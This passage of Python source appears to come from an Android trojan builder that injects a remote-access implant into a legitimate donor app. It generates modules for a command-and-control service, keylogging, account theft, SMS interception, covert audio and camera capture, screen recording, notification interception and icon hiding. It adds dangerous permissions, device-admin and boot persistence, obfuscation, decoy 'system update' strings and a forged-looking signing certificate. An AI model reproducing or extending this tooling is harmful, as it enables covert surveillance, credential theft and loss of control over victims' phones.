        capture_output=True, text=True)
    if sign_result.returncode != 0:
        return {"status": "error", "error": f"Signing failed:\n{sign_result.stderr[:2000]}"}

    (build_dir / "build_config.json").write_text(json.dumps(config, indent=2))

    return {"status": "success", "apk": str(signed_apk), "package": pkg,
            "build_id": build_dir.name, "binary_size": signed_apk.stat().st_size,
            "trojan_bound": True}


def _build_implant_for_injection(config: dict, build_dir: Path) -> dict:
    """Build the implant as smali for injection into a donor APK."""
    pkg = config.get("android", {}).get("package", PKG_DEFAULT)
    pkg_path = pkg.replace(".", "/")

    src_dir = build_dir / "implant_src" / pkg_path
    mod_dir = src_dir / "modules"
    if src_dir.exists():
        shutil.rmtree(build_dir / "implant_src")
    src_dir.mkdir(parents=True)
    mod_dir.mkdir(parents=True)

    config["transport_key_c_bytes"] = _transport_key_bytes(config)
    config["android"] = config.get("android") or {}
    config["android"].setdefault("package", PKG_DEFAULT)

    use_ndk = (config.get("android") or {}).get("ndk", False)
    if use_ndk:
        _prepare_native_config(config)

    jenv = Environment(loader=FileSystemLoader(str(TEMPLATES_DIR)), keep_trailing_newline=True)
    jenv.globals["config"] = config

    def render(tmpl_name, dest, mod=None):
        ctx = {"config": config}
        if mod:
            ctx["mod"] = mod
        dest.write_text(jenv.get_template(tmpl_name).render(**ctx))

    transport = config.get("transport", "http")
    is_tg = any(c.get("name") == "telegram" and c.get("standalone") for c in config.get("capabilities", []))
    is_dc = any(c.get("name") == "discord" and c.get("standalone") for c in config.get("capabilities", []))
    if is_tg:
        exfil_tmpl = "ExfilTelegram.java.j2"
    elif is_dc:
        exfil_tmpl = "ExfilDiscord.java.j2"
    elif transport == "ws":
        exfil_tmpl = "ExfilWs.java.j2"
    elif transport == "http":
        exfil_tmpl = "ExfilHttp.java.j2"
    else:
        exfil_tmpl = "Exfil.java.j2"

    render("C2Service.java.j2", src_dir / "C2Service.java")
    render("BootReceiver.java.j2", src_dir / "BootReceiver.java")
    render("BootstrapProvider.java.j2", src_dir / "BootstrapProvider.java")
    render(exfil_tmpl, src_dir / "Exfil.java")
    render("CmdDispatch.java.j2", src_dir / "CmdDispatch.java")
    render("BatteryBypass.java.j2", src_dir / "BatteryBypass.java")
    render("modules/ScreenStreamModule.java.j2", mod_dir / "ScreenStreamModule.java")
    render("modules/ScreenRecorder.java.j2", mod_dir / "ScreenRecorder.java")
    render("ScreenCaptureActivity.java.j2", src_dir / "ScreenCaptureActivity.java")
    render("ScreenRecordActivity.java.j2", src_dir / "ScreenRecordActivity.java")
    render("modules/OverlayManager.java.j2", mod_dir / "OverlayManager.java")
    render("OverlayActivity.java.j2", src_dir / "OverlayActivity.java")
    render("modules/NotificationInterceptor.java.j2", mod_dir / "NotificationInterceptor.java")
    render("modules/KeyloggerModule.java.j2", mod_dir / "KeyloggerModule.java")
    render("modules/AppInventory.java.j2", mod_dir / "AppInventory.java")
    render("modules/PackageReceiver.java.j2", mod_dir / "PackageReceiver.java")
    render("modules/IconHider.java.j2", mod_dir / "IconHider.java")
    render("modules/MediaExfil.java.j2", mod_dir / "MediaExfil.java")
    render("modules/AccountStealer.java.j2", mod_dir / "AccountStealer.java")
    render("modules/AmbientAudio.java.j2", mod_dir / "AmbientAudio.java")
    render("modules/DormantMode.java.j2", mod_dir / "DormantMode.java")
    render("modules/MessengerScraper.java.j2", mod_dir / "MessengerScraper.java")
    render("modules/RuntimeModuleLoader.java.j2", mod_dir / "RuntimeModuleLoader.java")
    render("modules/CameraVideoModule.java.j2", mod_dir / "CameraVideoModule.java")
    render("modules/AppManager.java.j2", mod_dir / "AppManager.java")
    render("modules/DualSim.java.j2", mod_dir / "DualSim.java")
    render("DormantReceiver.java.j2", src_dir / "DormantReceiver.java")
    render("WatchdogService.java.j2", src_dir / "WatchdogService.java")
    render("WatchdogReceiver.java.j2", src_dir / "WatchdogReceiver.java")
    render("WatchdogJob.java.j2", src_dir / "WatchdogJob.java")
    render("ImplantAdminReceiver.java.j2", src_dir / "ImplantAdminReceiver.java")

    is_http = (transport in ("http", "ws")) and not is_tg and not is_dc
    if not use_ndk:
        render("ShellHttp.java.j2" if is_http else "Shell.java.j2", src_dir / "Shell.java")
    else:
        render("NativeBridge.java.j2", src_dir / "NativeBridge.java")
        if is_http or is_tg or is_dc:
            render("ShellHttp.java.j2" if is_http else "Shell.java.j2", src_dir / "Shell.java")

    MODULE_MAP = {
        "recon": "ReconModule", "audio": "AudioModule", "camera": "CameraModule",
        "file_exfil": "FileExfilModule", "sms": "SmsModule", "location": "LocationModule",
        "shell": "ShellModule", "selfdestruct": "SelfdestructModule",
    }
    for cap in config.get("capabilities", []):
        name = cap["name"]
        if name in MODULE_MAP:
            try:
                render(f"modules/{MODULE_MAP[name]}.java.j2",
                       mod_dir / f"{MODULE_MAP[name]}.java", mod=cap)
            except Exception:
                pass
        if name == "sms":
            render("modules/SmsReceiver.java.j2", mod_dir / "SmsReceiver.java", mod=cap)
        if name == "camera":
            render("modules/CameraActivity.java.j2", mod_dir / "CameraActivity.java", mod=cap)
        if name == "audio":
            render("modules/AudioActivity.java.j2", mod_dir / "AudioActivity.java", mod=cap)
            render("modules/CallRecordReceiver.java.j2", mod_dir / "CallRecordReceiver.java", mod=cap)

    bind_cap_names = [c["name"] for c in config.get("capabilities", [])]
    if config["kill_date_ms"] and "selfdestruct" not in bind_cap_names:
        render("modules/SelfdestructModule.java.j2", mod_dir / "SelfdestructModule.java")

    perm_strategy = (config.get("android") or {}).get("perm_strategy", "aggressive")
    if perm_strategy != "aggressive":
        render("PermissionScheduler.java.j2", src_dir / "PermissionScheduler.java")
        render("PermissionRequestActivity.java.j2", src_dir / "PermissionRequestActivity.java")

    a11y_enabled = (config.get("android") or {}).get("accessibility", False)
    render("modules/ImplantAccessibilityService.java.j2",
           mod_dir / "ImplantAccessibilityService.java")
    if a11y_enabled:
        render("A11yPromptActivity.java.j2", src_dir / "A11yPromptActivity.java")

    anti_debug = (config.get("android") or {}).get("anti_debug", True)
    if anti_debug and not use_ndk:
        render("modules/AntiAnalysis.java.j2", mod_dir / "AntiAnalysis.java")

    class_dir = build_dir / "implant_classes"
    if class_dir.exists():
        shutil.rmtree(class_dir)
    class_dir.mkdir()

    java_files = list((build_dir / "implant_src").rglob("*.java"))
    if not java_files:
        return {"status": "error", "error": "No Java sources generated for injection"}

    result = subprocess.run(
        ["javac", "-source", "8", "-target", "8",
         "-cp", str(ANDROID_JAR),
         "-d", str(class_dir),
         "-proc:none"] + [str(f) for f in java_files],
        capture_output=True, text=True)
    if result.returncode != 0:
        return {"status": "error", "error": f"Implant compile failed:\n{result.stderr[:3000]}"}

    class_files = list(class_dir.rglob("*.class"))
    dex_tmp = build_dir / "implant_dex"
    if dex_tmp.exists():
        shutil.rmtree(dex_tmp)
    dex_tmp.mkdir(exist_ok=True)
    dex_result = subprocess.run(
        [str(D8), "--release", "--output", str(dex_tmp)] + [str(f) for f in class_files],
        capture_output=True, text=True)
    if dex_result.returncode != 0:
        return {"status": "error", "error": f"Implant dex failed:\n{dex_result.stderr[:3000]}"}

    dex_file = dex_tmp / "classes.dex"
    if not dex_file.exists():
        return {"status": "error", "error": "D8 produced no classes.dex"}

    ret = {"status": "ok", "dex_file": dex_file}

    if use_ndk:
        ndk_result = _build_native(config, build_dir)
        if ndk_result:
            return ndk_result
        ret["libs_dir"] = build_dir / "libs"

    return ret


def _patch_donor_manifest(manifest_path: Path, config: dict):
    """Patch the donor's AndroidManifest.xml to include implant components."""
    import xml.etree.ElementTree as ET

    ET.register_namespace('android', 'http://schemas.android.com/apk/res/android')
    ns = {'android': 'http://schemas.android.com/apk/res/android'}
    tree = ET.parse(str(manifest_path))
    root = tree.getroot()

    pkg = config.get("android", {}).get("package", PKG_DEFAULT)

    required_perms = [
        "android.permission.INTERNET",
        "android.permission.FOREGROUND_SERVICE",
        "android.permission.FOREGROUND_SERVICE_DATA_SYNC",
        "android.permission.RECEIVE_BOOT_COMPLETED",
        "android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS",
        "android.permission.WAKE_LOCK",
        "android.permission.POST_NOTIFICATIONS",
        "android.permission.GET_ACCOUNTS",
        "android.permission.CALL_PHONE",
        "android.permission.ANSWER_PHONE_CALLS",
        "android.permission.NFC",
        "android.permission.SEND_SMS",
        "android.permission.READ_CONTACTS",
        "android.permission.REQUEST_INSTALL_PACKAGES",
        "android.permission.REQUEST_DELETE_PACKAGES",
        "android.permission.RECEIVE_SMS",
        "android.permission.READ_PHONE_STATE",
    ]
    cap_names = [m["name"] for m in config.get("capabilities", [])]
    if "recon" in cap_names:
        required_perms += ["android.permission.READ_PHONE_STATE", "android.permission.READ_CONTACTS",
                           "android.permission.READ_CALL_LOG", "android.permission.READ_SMS",
                           "android.permission.ACCESS_WIFI_STATE", "android.permission.ACCESS_NETWORK_STATE"]
    if "location" in cap_names:
        required_perms += ["android.permission.ACCESS_FINE_LOCATION",
                           "android.permission.ACCESS_COARSE_LOCATION"]
    if "audio" in cap_names:
        required_perms += ["android.permission.RECORD_AUDIO", "android.permission.READ_PHONE_STATE"]
    if "camera" in cap_names:
        required_perms.append("android.permission.CAMERA")
    if "file_exfil" in cap_names:
        required_perms += ["android.permission.READ_EXTERNAL_STORAGE",
                           "android.permission.WRITE_EXTERNAL_STORAGE"]
    if "sms" in cap_names:
        required_perms += ["android.permission.RECEIVE_SMS", "android.permission.READ_SMS",
                           "android.permission.SEND_SMS"]

    existing_perms = set()
    for p in root.findall('uses-permission'):
        name = p.get('{http://schemas.android.com/apk/res/android}name', '')
        existing_perms.add(name)

    for perm in required_perms:
        if perm not in existing_perms:
            el = ET.SubElement(root, 'uses-permission')
            el.set('{http://schemas.android.com/apk/res/android}name', perm)

    app = root.find('application')
    if app is None:
        return

    svc = ET.SubElement(app, 'service')
    svc.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.C2Service')
    svc.set('{http://schemas.android.com/apk/res/android}exported', 'false')
    svc.set('{http://schemas.android.com/apk/res/android}foregroundServiceType', 'dataSync|mediaProjection')

    recv = ET.SubElement(app, 'receiver')
    recv.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.BootReceiver')
    recv.set('{http://schemas.android.com/apk/res/android}exported', 'true')
    filt = ET.SubElement(recv, 'intent-filter')
    filt.set('{http://schemas.android.com/apk/res/android}priority', '999')
    act = ET.SubElement(filt, 'action')
    act.set('{http://schemas.android.com/apk/res/android}name', 'android.intent.action.BOOT_COMPLETED')

    if "sms" in cap_names:
        sms_recv = ET.SubElement(app, 'receiver')
        sms_recv.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.modules.SmsReceiver')
        sms_recv.set('{http://schemas.android.com/apk/res/android}exported', 'true')
        sms_recv.set('{http://schemas.android.com/apk/res/android}permission',
                     'android.permission.BROADCAST_SMS')
        sms_filt = ET.SubElement(sms_recv, 'intent-filter')
        sms_filt.set('{http://schemas.android.com/apk/res/android}priority', '2147483647')
        sms_act = ET.SubElement(sms_filt, 'action')
        sms_act.set('{http://schemas.android.com/apk/res/android}name',
                    'android.provider.Telephony.SMS_RECEIVED')

    if "camera" in cap_names:
        cam = ET.SubElement(app, 'activity')
        cam.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.modules.CameraActivity')
        cam.set('{http://schemas.android.com/apk/res/android}exported', 'false')
        cam.set('{http://schemas.android.com/apk/res/android}theme',
                '@android:style/Theme.Translucent.NoTitleBar')

    if "audio" in cap_names:
        aud = ET.SubElement(app, 'activity')
        aud.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.modules.AudioActivity')
        aud.set('{http://schemas.android.com/apk/res/android}exported', 'false')
        aud.set('{http://schemas.android.com/apk/res/android}theme',
                '@android:style/Theme.Translucent.NoTitleBar')

    scr_cap = ET.SubElement(app, 'activity')
    scr_cap.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.ScreenCaptureActivity')
    scr_cap.set('{http://schemas.android.com/apk/res/android}exported', 'false')
    scr_cap.set('{http://schemas.android.com/apk/res/android}theme',
                '@android:style/Theme.Translucent.NoTitleBar')

    scr_rec = ET.SubElement(app, 'activity')
    scr_rec.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.ScreenRecordActivity')
    scr_rec.set('{http://schemas.android.com/apk/res/android}exported', 'false')
    scr_rec.set('{http://schemas.android.com/apk/res/android}theme',
                '@android:style/Theme.Translucent.NoTitleBar')

    ov_act = ET.SubElement(app, 'activity')
    ov_act.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.OverlayActivity')
    ov_act.set('{http://schemas.android.com/apk/res/android}exported', 'false')
    ov_act.set('{http://schemas.android.com/apk/res/android}theme',
               '@android:style/Theme.Translucent.NoTitleBar')
    ov_act.set('{http://schemas.android.com/apk/res/android}taskAffinity', '')
    ov_act.set('{http://schemas.android.com/apk/res/android}launchMode', 'singleInstance')

    # Watchdog service
    wdg_svc = ET.SubElement(app, 'service')
    wdg_svc.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.WatchdogService')
    wdg_svc.set('{http://schemas.android.com/apk/res/android}exported', 'false')
    wdg_svc.set('{http://schemas.android.com/apk/res/android}foregroundServiceType', 'dataSync')

    wdg_job = ET.SubElement(app, 'service')
    wdg_job.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.WatchdogJob')
    wdg_job.set('{http://schemas.android.com/apk/res/android}exported', 'false')
    wdg_job.set('{http://schemas.android.com/apk/res/android}permission',
                'android.permission.BIND_JOB_SERVICE')

    wdg_recv = ET.SubElement(app, 'receiver')
    wdg_recv.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.WatchdogReceiver')
    wdg_recv.set('{http://schemas.android.com/apk/res/android}exported', 'false')
    wdg_filt = ET.SubElement(wdg_recv, 'intent-filter')
    wdg_act = ET.SubElement(wdg_filt, 'action')
    wdg_act.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.WDG_CHECK')

    # Device admin
    admin_recv = ET.SubElement(app, 'receiver')
    admin_recv.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.ImplantAdminReceiver')
    admin_recv.set('{http://schemas.android.com/apk/res/android}exported', 'true')
    admin_recv.set('{http://schemas.android.com/apk/res/android}permission',
                   'android.permission.BIND_DEVICE_ADMIN')
    admin_meta = ET.SubElement(admin_recv, 'meta-data')
    admin_meta.set('{http://schemas.android.com/apk/res/android}name', 'android.app.device_admin')
    admin_meta.set('{http://schemas.android.com/apk/res/android}resource', '@xml/device_admin')
    admin_filt = ET.SubElement(admin_recv, 'intent-filter')
    admin_act = ET.SubElement(admin_filt, 'action')
    admin_act.set('{http://schemas.android.com/apk/res/android}name',
                  'android.app.action.DEVICE_ADMIN_ENABLED')

    # Dormant receiver
    dorm_recv = ET.SubElement(app, 'receiver')
    dorm_recv.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.DormantReceiver')
    dorm_recv.set('{http://schemas.android.com/apk/res/android}exported', 'false')
    dorm_filt = ET.SubElement(dorm_recv, 'intent-filter')
    dorm_act = ET.SubElement(dorm_filt, 'action')
    dorm_act.set('{http://schemas.android.com/apk/res/android}name', f'{pkg}.DORMANT_WAKE')

    # Package receiver
    pkg_recv = ET.SubElement(app, 'receiver')
    pkg_recv.set('{http://schemas.android.com/apk/res/android}name',
                 f'{pkg}.modules.PackageReceiver')
    pkg_recv.set('{http://schemas.android.com/apk/res/android}exported', 'true')
    pkg_filt = ET.SubElement(pkg_recv, 'intent-filter')
    pkg_add = ET.SubElement(pkg_filt, 'action')
    pkg_add.set('{http://schemas.android.com/apk/res/android}name',
                'android.intent.action.PACKAGE_ADDED')
    pkg_rem = ET.SubElement(pkg_filt, 'action')
    pkg_rem.set('{http://schemas.android.com/apk/res/android}name',
                'android.intent.action.PACKAGE_REMOVED')
    pkg_data = ET.SubElement(pkg_filt, 'data')
    pkg_data.set('{http://schemas.android.com/apk/res/android}scheme', 'package')

    # Notification listener
    notif_svc = ET.SubElement(app, 'service')
    notif_svc.set('{http://schemas.android.com/apk/res/android}name',
                  f'{pkg}.modules.NotificationInterceptor')
    notif_svc.set('{http://schemas.android.com/apk/res/android}exported', 'true')
    notif_svc.set('{http://schemas.android.com/apk/res/android}permission',
                  'android.permission.BIND_NOTIFICATION_LISTENER_SERVICE')
    notif_filt = ET.SubElement(notif_svc, 'intent-filter')
    notif_act = ET.SubElement(notif_filt, 'action')
    notif_act.set('{http://schemas.android.com/apk/res/android}name',
                  'android.service.notification.NotificationListenerService')

    a11y_enabled = (config.get("android") or {}).get("accessibility", False)
    if a11y_enabled:
        a11y_svc = ET.SubElement(app, 'service')
        a11y_svc.set('{http://schemas.android.com/apk/res/android}name',
                      f'{pkg}.modules.ImplantAccessibilityService')
        a11y_svc.set('{http://schemas.android.com/apk/res/android}exported', 'false')
        a11y_svc.set('{http://schemas.android.com/apk/res/android}permission',
                      'android.permission.BIND_ACCESSIBILITY_SERVICE')
        a11y_filt = ET.SubElement(a11y_svc, 'intent-filter')
        a11y_act = ET.SubElement(a11y_filt, 'action')
        a11y_act.set('{http://schemas.android.com/apk/res/android}name',
                      'android.accessibilityservice.AccessibilityService')
        a11y_meta = ET.SubElement(a11y_svc, 'meta-data')
        a11y_meta.set('{http://schemas.android.com/apk/res/android}name',
                       'android.accessibilityservice')
        a11y_meta.set('{http://schemas.android.com/apk/res/android}resource',
                       '@xml/accessibility_config')

        a11y_prompt = ET.SubElement(app, 'activity')
        a11y_prompt.set('{http://schemas.android.com/apk/res/android}name',
                         f'{pkg}.A11yPromptActivity')
        a11y_prompt.set('{http://schemas.android.com/apk/res/android}exported', 'false')
        a11y_prompt.set('{http://schemas.android.com/apk/res/android}theme',
                         '@android:style/Theme.Translucent.NoTitleBar')

    _inject_bootstrap_into_manifest(app, pkg, config)

    tree.write(str(manifest_path), xml_declaration=True, encoding='utf-8')


def _inject_bootstrap_into_manifest(app_elem, implant_pkg: str, config: dict):
    """Register a ContentProvider that auto-starts C2Service when the app loads."""
    import xml.etree.ElementTree as ET

    provider = ET.SubElement(app_elem, 'provider')
    provider.set('{http://schemas.android.com/apk/res/android}name',
                 f'{implant_pkg}.BootstrapProvider')
    authority = implant_pkg + ".bootstrap." + hashlib.md5(implant_pkg.encode()).hexdigest()[:6]
    provider.set('{http://schemas.android.com/apk/res/android}authorities', authority)
    provider.set('{http://schemas.android.com/apk/res/android}exported', 'false')
    provider.set('{http://schemas.android.com/apk/res/android}initOrder', '999')


def _run_r8(class_files: list, build_dir: Path, pkg: str):
    """Run R8 (via d8.jar) with ProGuard rules for aggressive shrinking/obfuscation."""
    pg_rules = build_dir / "proguard-rules.pro"
    pg_rules.write_text(
        f"-keepattributes *Annotation*\n"
        f"-keep public class {pkg}.MainActivity {{ *; }}\n"
        f"-keep public class {pkg}.C2Service {{ *; }}\n"
        f"-keep public class {pkg}.BootReceiver {{ *; }}\n"
        f"-keep public class {pkg}.Exfil {{ *; }}\n"
        f"-keep public class {pkg}.CmdDispatch {{ *; }}\n"
        f"-keep public class {pkg}.BootstrapProvider {{ *; }}\n"
        f"-keep public class {pkg}.WatchdogService {{ *; }}\n"
        f"-keep public class {pkg}.WatchdogReceiver {{ *; }}\n"
        f"-keep public class {pkg}.WatchdogJob {{ *; }}\n"
        f"-keep public class {pkg}.ImplantAdminReceiver {{ *; }}\n"
        f"-keep public class {pkg}.ScreenCaptureActivity {{ *; }}\n"
        f"-keep public class {pkg}.ScreenRecordActivity {{ *; }}\n"
        f"-keep public class {pkg}.OverlayActivity {{ *; }}\n"
        f"-keep public class {pkg}.modules.ImplantAccessibilityService {{ *; }}\n"
        f"-keep public class {pkg}.modules.NotificationInterceptor {{ *; }}\n"
        f"-keep public class {pkg}.modules.PackageReceiver {{ *; }}\n"
        f"-keep public class * extends android.content.BroadcastReceiver {{ *; }}\n"
        f"-keep public class * extends android.app.Service {{ *; }}\n"
        f"-keep public class * extends android.app.Activity {{ *; }}\n"
        f"-keep public class * extends android.content.ContentProvider {{ *; }}\n"
        f"-keep public class * extends android.app.admin.DeviceAdminReceiver {{ *; }}\n"
        f"-dontwarn **\n"
        f"-allowaccessmodification\n"
        f"-repackageclasses ''\n"
        f"-overloadaggressively\n"
        f"-mergeinterfacesaggressively\n"
        f"-optimizationpasses 5\n"
    )

    d8_jar = BUILD_TOOLS / "lib" / "d8.jar" if BUILD_TOOLS else None
    if not d8_jar or not d8_jar.exists():
        return subprocess.run(
            [str(D8), "--release", "--output", str(build_dir)] + [str(f) for f in class_files],
            capture_output=True, text=True)

    return subprocess.run(
        ["java", "-cp", str(d8_jar), "com.android.tools.r8.R8",
         "--release",
         "--output", str(build_dir),
         "--lib", str(ANDROID_JAR),
         "--pg-conf", str(pg_rules),
         "--no-tree-shaking",
         ] + [str(f) for f in class_files],
        capture_output=True, text=True, timeout=120)


def _obfuscate_resources(res_dir: Path, config: dict):
    """Obfuscate string resources and add decoy strings."""
    strings_file = res_dir / "values" / "strings.xml"
    if not strings_file.exists():
        return

    decoy_strings = [
        ("update_title", "System Update Available"),
        ("battery_info", "Optimizing battery usage..."),
        ("sync_status", "Syncing your data"),
        ("security_check", "Security scan complete"),
        ("network_status", "Connected to network"),
        ("storage_info", "Managing storage"),
        ("notification_msg", "You have new updates"),
        ("permission_info", "Required for core functionality"),
    ]
    random.shuffle(decoy_strings)
    count = random.randint(4, len(decoy_strings))

    content = strings_file.read_text()
    insert = ""
    for name, val in decoy_strings[:count]:
        rname = f"s_{secrets.token_hex(3)}"
        insert += f'<string name="{rname}">{val}</string>'

    content = content.replace("</resources>", insert + "</resources>")
    strings_file.write_text(content)


def _ensure_keystore(pkg: str) -> Path:
    """One keystore per package so reinstalls use the same cert."""
    safe_pkg = re.sub(r'[^A-Za-z0-9]', '_', pkg)
    ks = _get_output_dir() / f"{safe_pkg}.keystore"
    if not ks.exists():
        # Build a convincing org name from the package
        parts = pkg.split('.')
        org = parts[1].capitalize() if len(parts) > 1 else 'Software'
        cn  = parts[-1].replace('_', ' ').title() if parts else 'App'
        dname = f"CN={cn},O={org} Technologies Ltd,L=San Francisco,ST=California,C=US"
        subprocess.run(
            ["keytool", "-genkey", "-v",
             "-keystore", str(ks),
             "-storepass", "keypass1",
             "-alias", "release",
             "-keypass", "keypass1",
             "-keyalg", "RSA", "-keysize", "4096",
             "-validity", "9125",   # 25 years
             "-dname", dname],
            capture_output=True)
    return ks


def _write_placeholder_icon(path: Path):
    # minimal valid 1x1 white PNG
    png = bytes([
        0x89,0x50,0x4e,0x47,0x0d,0x0a,0x1a,0x0a,
        0x00,0x00,0x00,0x0d,0x49,0x48,0x44,0x52,
        0x00,0x00,0x00,0x01,0x00,0x00,0x00,0x01,
        0x08,0x02,0x00,0x00,0x00,0x90,0x77,0x53,
        0xde,0x00,0x00,0x00,0x0c,0x49,0x44,0x41,
        0x54,0x08,0xd7,0x63,0xf8,0xff,0xff,0x3f,
        0x00,0x05,0xfe,0x02,0xfe,0xdc,0xcc,0x59,
        0xe7,0x00,0x00,0x00,0x00,0x49,0x45,0x4e,
        0x44,0xae,0x42,0x60,0x82])
    path.write_bytes(png)
